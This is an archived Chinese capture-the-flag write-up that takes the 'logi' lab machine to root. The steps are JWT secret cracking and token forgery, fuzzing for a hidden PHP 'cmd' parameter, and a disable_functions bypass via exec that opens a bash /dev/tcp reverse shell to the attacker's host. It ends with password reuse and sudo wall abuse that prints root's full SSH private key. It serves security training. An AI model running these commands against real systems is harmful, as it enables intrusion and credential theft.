---
title: logi[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_logi
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: JWT伪造绕过身份验证，命令注入绕过禁用函数获Shell，利用弱密码横向移动，并通过wall命令提权获取root权限。
license: 版权归原作者所有
content_hash: sha256:a16c71b998892346bf6aae86a46c69e8f1a80aa8b3bef09e2203772727504be2
---

> **原文标题**：logi[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_logi>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# arp-scan -l | grep PCS
3192.168.31.194  08:00:27:18:03:eb       PCS Systemtechnik GmbH
4
5┌──(root㉿kali)-[~]
6└─# IP=192.168.31.194
7
```

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# nmap -sV -sC -A $IP -Pn
3Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-30 14:25 EDT
4Nmap scan report for logi (192.168.31.194)
5Host is up (0.0017s latency).
6Not shown: 998 closed tcp ports (reset)
7PORT   STATE SERVICE VERSION
822/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
9| ssh-hostkey:
10|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
11|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
12|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
1380/tcp open  http    Apache httpd 2.4.62 ((Debian))
14|_http-title: TI15 AME\xE5\x8A\xA9\xE5\xA8\x81
15|_http-server-header: Apache/2.4.62 (Debian)
16MAC Address: 08:00:27:18:03:EB (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
17Device type: general purpose
18Running: Linux 4.X|5.X
19OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
20OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4)
21Network Distance: 1 hop
22Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
23
24TRACEROUTE
25HOP RTT     ADDRESS
261   1.65 ms logi (192.168.31.194)
27
28OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
29Nmap done: 1 IP address (1 host up) scanned in 8.23 seconds
```

先看看首页有啥

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# curl -s $IP
3...
4<!--ame:jiayouachunyu-->
```

# 目录扫描

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.31.194
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              zip,shtml,php,php3,tar,gz,txt,html,bk,bak
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/.php                 (Status: 403) [Size: 278]
19/index.html           (Status: 200) [Size: 3281]
20/.html                (Status: 403) [Size: 278]
21/user                 (Status: 200) [Size: 2170]
22/user.php             (Status: 200) [Size: 2170]
23/admin                (Status: 200) [Size: 1576]
24/admin.php            (Status: 200) [Size: 1576]
25/.html                (Status: 403) [Size: 278]
26/.php                 (Status: 403) [Size: 278]
27/server-status        (Status: 403) [Size: 278]
28Progress: 2426160 / 2426171 (100.00%)
29===============================================================
30Finished
31===============================================================
```

用 `ame:jiayouachunyu` 登录进 user.php 了，拿到 jwt

text

```
1eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJtb2JhbiIsImlhdCI6MTc1OTI1NzEwMywiZXhwIjoxNzU5MjYwNzAzLCJzdWIiOiJhbWUiLCJyb2xlIjoidXNlciJ9.iMbyjqjyjHxyQlTLdU8KmYdq7WlfnFQbQleI8-8lLpE
```

用 `jwt_tool` 爆破 jwt

cmd

```cmd
1┌──(kali㉿kali)-[~/Desktop/jwt_tool]
2└─$ python jwt_tool.py eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJtb2JhbiIsImlhdCI6MTc1OTIxNDAwNSwiZXhwIjoxNzU5MjE3NjA1LCJzdWIiOiJhbWUiLCJyb2xlIjoidXNlciJ9.3_7R14x70FFFh6OI43EOvm31WwHKtQmS7s-hUdm7y1g -C -d "/usr/share/wordlists/rockyou.txt"
3
4        \   \        \         \          \                    \
5   \__   |   |  \     |\__    __| \__    __|                    |
6         |   |   \    |      |          |       \         \     |
7         |        \   |      |          |    __  \     __  \    |
8  \      |      _     |      |          |   |     |   |     |   |
9   |     |     / \    |      |          |   |     |   |     |   |
10\        |    /   \   |      |          |\        |\        |   |
11 \______/ \__/     \__|   \__|      \__| \______/  \______/ \__|
12 Version 2.3.0                \______|             @ticarpi
13
14/home/kali/.jwt_tool/jwtconf.ini
15Original JWT:
16
17[+] nevergiveup is the CORRECT key!
18You can tamper/fuzz the token contents (-T/-I) and sign it using:
19python3 jwt_tool.py [options here] -S hs256 -p "nevergiveup"
```

得到密钥 `nevergiveup`

在 [JSON Web Tokens](https://www.jwt.io/) 解析发现 payload 是：

json

```json
1{
2  "iss": "moban",
3  "iat": 1759257103,
4  "exp": 1759260703,
5  "sub": "ame",
6  "role": "user"
7}
```

修改为：

json

```json
1{
2  "iss": "moban",
3  "iat": 1759257103,
4  "exp": 1759260703,
5  "sub": "ame",
6  "role": "admin"
7}
```

然后重新编码得到：

text

```
1eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJtb2JhbiIsImlhdCI6MTc1OTI1NzEwMywiZXhwIjoxNzU5MjYwNzAzLCJzdWIiOiJhbWUiLCJyb2xlIjoiYWRtaW4ifQ.LeStfNXO7i1_t7bhnHM7HL0uqMUoKC56XxQy3xkcjhQ
```

浏览器改一下 cookie 就进去了

html

```html
1<!doctype html>
2<html lang="zh-CN">
3<head>
4  <meta charset="utf-8">
5  <meta name="viewport" content="width=device-width,initial-scale=1">
6  <title>Admin Area</title>
7  <style>
8  body{font-family:Segoe UI,Microsoft Yahei,Arial;background:#071029;color:#e6eef8;padding:30px}
9  .card{max-width:900px;margin:30px auto;padding:20px;background:#081428;border-radius:8px}
10  .btn{display:inline-block;padding:8px 12px;border-radius:6px;background:#1e90ff;color:#fff;text-decoration:none}
11  .notice{color:#9fb0cc;margin-top:8px}
12  </style>
13</head>
14<body>
15<div class="card">
16  <h2>欢迎 — 管理员</h2>
17  <p>你好，ame。你的身份已通过验证。</p>
18
19  <div style="margin:16px 0;padding:12px;background:#061226;border-radius:6px">
20   <p><strong>karsakarsa369.php</strong></p>
21    <p>https://www.jwt.io/</p>
22  </div>
23</div>
24</body>
25</html>
```

根据提示来到 `$IP/karsakarsa369.php`

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# curl -s $IP/karsakarsa369.php
3fuzz
```

提示说要 fuzz

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# ffuf -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt:FUZZ -u http://$IP/karsakarsa369.php?FUZZ=test -fs 4 -c
3
4        /'___\  /'___\           /'___\
5       /\ \__/ /\ \__/  __  __  /\ \__/
6       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
7        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
8         \ \_\   \ \_\  \ \____/  \ \_\
9          \/_/    \/_/   \/___/    \/_/
10
11       v2.1.0-dev
12________________________________________________
13
14 :: Method           : GET
15 :: URL              : http://192.168.31.194/karsakarsa369.php?FUZZ=test
16 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
17 :: Follow redirects : false
18 :: Calibration      : false
19 :: Timeout          : 10
20 :: Threads          : 40
21 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
22 :: Filter           : Response size: 4
23________________________________________________
24
25:: Progress: [220559/220559] :: Job [1/1] :: 2040 req/sec :: Duration: [0:01:43] :: Errors: 0 ::
```

换了几个字典都没扫出来，猜测可能已经执行成功了只是没回显，试试看时间盲注

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# ffuf -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt:FUZZ -u "http://$IP/karsakarsa369.php?FUZZ=sleep(5)%3b" -mt '>4000' -timeout 10 -t 40 -c
3
4        /'___\  /'___\           /'___\
5       /\ \__/ /\ \__/  __  __  /\ \__/
6       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
7        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
8         \ \_\   \ \_\  \ \____/  \ \_\
9          \/_/    \/_/   \/___/    \/_/
10
11       v2.1.0-dev
12________________________________________________
13
14 :: Method           : GET
15 :: URL              : http://192.168.31.194/karsakarsa369.php?FUZZ=sleep(5)%3b
16 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
17 :: Follow redirects : false
18 :: Calibration      : false
19 :: Timeout          : 10
20 :: Threads          : 40
21 :: Matcher          : Response time: >4000
22________________________________________________
23
24cmd                     [Status: 200, Size: 4, Words: 1, Lines: 1, Duration: 5013ms]
25:: Progress: [220559/220559] :: Job [1/1] :: 8000 req/sec :: Duration: [0:01:30] :: Errors: 0 ::
```

扫出来参数 `cmd` 了，写个反弹 shell

一开始用 `system` 函数被拦了，看看被 ban 了哪些函数

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# curl -g "http://$IP/karsakarsa369.php?cmd=print_r(ini_get('disable_functions'));"
3fuzzsystem,passthru,shell_exec,proc_open,pcntl_exec,dl
```

`exec` 没被 ban，就它了

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# curl -g "http://$IP/karsakarsa369.php?cmd=exec(%22bash%20-c%20'bash%20-i%20%3E%26%20/dev/tcp/192.168.31.58/4444%200%3E%261'%22);"
3
4┌──(root㉿kali)-[~]
5└─# nc -lvnp 4444
6listening on [any] 4444 ...
7connect to [192.168.31.58] from (UNKNOWN) [192.168.31.194] 59080
8bash: cannot set terminal process group (417): Inappropriate ioctl for device
9bash: no job control in this shell
10www-data@logi:/var/www/html$ id
11id
12uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

稳定 shell

text

```
1Ctrl + Z
2stty raw -echo; fg
3reset xterm
4export TERM=xterm
5export SHELL=/bin/bash
```

# 横向移动

查看最近修改的文件

cmd

```cmd
1www-data@logi:/var/www/html$ find /var -type f -printf '%T@ %TY-%Tm-%Td %TH:%TM %p\n' 2>/dev/null | sort -nr | head -n 100 | cut -d' ' -f2-
2...
32025-09-28 10:47 /var/backups/passwd
4...
```

疑似密码文件

cmd

```cmd
1www-data@logi:/var/www/html$ cat /var/backups/passwd
2xiangwozheyangderen
```

尝试登录 `ame`

cmd

```cmd
1www-data@logi:/var/www/html$ su ame
2Password:
3ame@logi:/var/www/html$ id
4uid=1000(ame) gid=1000(ame) groups=1000(ame)
```

# 提权

列出当前用户允许通过 sudo 执行的命令

cmd

```cmd
1ame@logi:~$ sudo -l
2Matching Defaults entries for ame on logi:
3    env_reset, mail_badpass,
4    secure_path=/usr/local/sbin\:/usr/local/bin\://sbin\:/usr/bin\:/sbin\:/bin
5
6User ame may run the following commands on logi:
7    (ALL) NOPASSWD: /usr/bin/wall
```

查询 [wall | GTFOBins](https://gtfobins.github.io/gtfobins/wall/#sudo) 发现可用于提权

> The textual file is dumped on the current TTY (neither to `stdout` nor to `stderr`).
>
> If the binary is allowed to run as superuser by `sudo`, it does not drop the elevated privileges and may be used to access the file system, escalate or maintain privileged access.
>
> > LFILE=file_to_read
> > sudo wall —nobanner “$LFILE”

bash

```bash
1ame@logi:~$ sudo wall --nobanner "/root/.ssh/id_rsa"
2ame@logi:~$
```

然而这里却没有输出，这是因为 `wall` 命令的功能不是将内容输出到当前的 shell，而是将消息“广播”给所有当前登录到系统的用户的终端（TTY）
当前所在的 `www-data` -> `su ame` 的会话是一个反弹 shell，这种 shell 不被系统视为一个标准的、交互式的登录终端（TTY），它本质上只是一个 socket 重定向了 `/bin/bash` 的输入输出流，因此当 `wall` 命令执行时反弹 shell 不在广播目标列表里

通过 ssh 登录再执行就好了

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# ssh ame@$IP
3The authenticity of host '192.168.31.194 (192.168.31.194)' can't be established.
4ED25519 key fingerprint is SHA256:O2iH79i8PgOwV/Kp8ekTYyGMG8iHT+YlWuYC85SbWSQ.
5This host key is known by the following other names/addresses:
6    ~/.ssh/known_hosts:2: [hashed name]
7    ~/.ssh/known_hosts:4: [hashed name]
8Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
9Warning: Permanently added '192.168.31.194' (ED25519) to the list of known hosts.
10ame@192.168.31.194's password:
11Linux logi 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64
12
13The programs included with the Debian GNU/Linux system are free software;
14the exact distribution terms for each program are described in the
15individual files in /usr/share/doc/*/copyright.
16
17Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
18permitted by applicable law.
19Last login: Sun Sep 28 10:35:26 2025 from 172.20.10.11
20ame@logi:~$ sudo wall --nobanner "/root/.ssh/id_rsa"
21
22-----BEGIN OPENSSH PRIVATE KEY-----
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
69yFwO2nf1b1w/AAAACXJvb3RAbG9naQE=
70-----END OPENSSH PRIVATE KEY-----
```

把私钥保存到一个攻击机上（我这里命名为 `id_rsa_logi`），清理掉每行末尾的空格和制表符后使用私钥登录

cmd

```cmd
1┌──(root㉿kali)-[/home/kali/Desktop]
2└─# sed -i 's/[ \t]*$//' id_rsa_logi
3
4┌──(root㉿kali)-[/home/kali/Desktop]
5└─# chmod 600 id_rsa_logi
6
7┌──(root㉿kali)-[/home/kali/Desktop]
8└─# ssh -i id_rsa_logi root@$IP
9Linux logi 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64
10
11The programs included with the Debian GNU/Linux system are free software;
12the exact distribution terms for each program are described in the
13individual files in /usr/share/doc/*/copyright.
14
15Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
16permitted by applicable law.
17Last login: Mon Sep 29 07:40:55 2025 from ::1
18root@logi:~# id
19uid=0(root) gid=0(root) groups=0(root)
```

text

```
1root@logi:~# cat /home/ame/user.txt
2user:{niudexiongdiniude}
3root@logi:~# cat /root/provemyself.txt
4root{xiangrootzheyangderen}
```
